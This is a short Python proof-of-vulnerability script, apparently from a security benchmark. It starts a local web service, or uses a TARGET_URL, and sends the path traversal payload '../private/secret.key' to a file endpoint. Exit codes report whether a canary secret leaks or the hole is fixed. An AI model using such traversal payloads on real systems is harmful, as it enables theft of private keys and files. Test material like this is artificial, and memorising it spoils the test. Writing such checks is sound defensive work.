import os
from pathlib import Path
import subprocess
import sys
import time
from urllib.error import HTTPError
from urllib.parse import quote
from urllib.request import urlopen


def _start_service() -> tuple[subprocess.Popen, str]:
    app_path = Path(__file__).resolve().parent / "src" / "app.py"
    proc = subprocess.Popen(
        [sys.executable, str(app_path), "--port", "0"],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
    )
    deadline = time.time() + 5.0
    while time.time() < deadline:
        if proc.poll() is not None:
            stderr = proc.stderr.read() if proc.stderr else ""
            raise RuntimeError(f"Service exited prematurely (rc={proc.returncode}): {stderr}")
        if proc.stdout:
            line = proc.stdout.readline().strip()
            if line.startswith("LISTENING:"):
                host_port = line.split("LISTENING:", 1)[1]
                return proc, f"http://{host_port}"
        time.sleep(0.05)
    proc.kill()
    raise RuntimeError("Timed out waiting for service startup")


def main() -> int:
    proc = None
    base_url = os.getenv("TARGET_URL", "").rstrip("/")
    try:
        if not base_url:
            proc, base_url = _start_service()

        payload = "../private/secret.key"
        url = f"{base_url}/file?name={quote(payload)}"
        try:
            with urlopen(url, timeout=5) as resp:
                status = resp.status
                body = resp.read().decode("utf-8", errors="replace")
        except HTTPError as err:
            status = err.code
            body = err.read().decode("utf-8", errors="replace")

        if status == 200 and "SECRET_CANARY_99182" in body:
            print(f"[CWE-22 PoV] Path traversal succeeded (HTTP {status}): {body.strip()}")
            return 0

        if status >= 500:
            print(f"[CWE-22 PoV] Server error (HTTP {status}): {body}")
            return 2

        print(f"[CWE-22 PoV] Path traversal blocked/fixed (HTTP {status}): {body}")
        return 1
    except Exception as exc:
        print(f"[CWE-22 PoV] Execution error: {exc}", file=sys.stderr)
        return 2
    finally:
        if proc is not None:
            proc.terminate()
            try:
                proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                proc.kill()


if __name__ == "__main__":
    sys.exit(main())
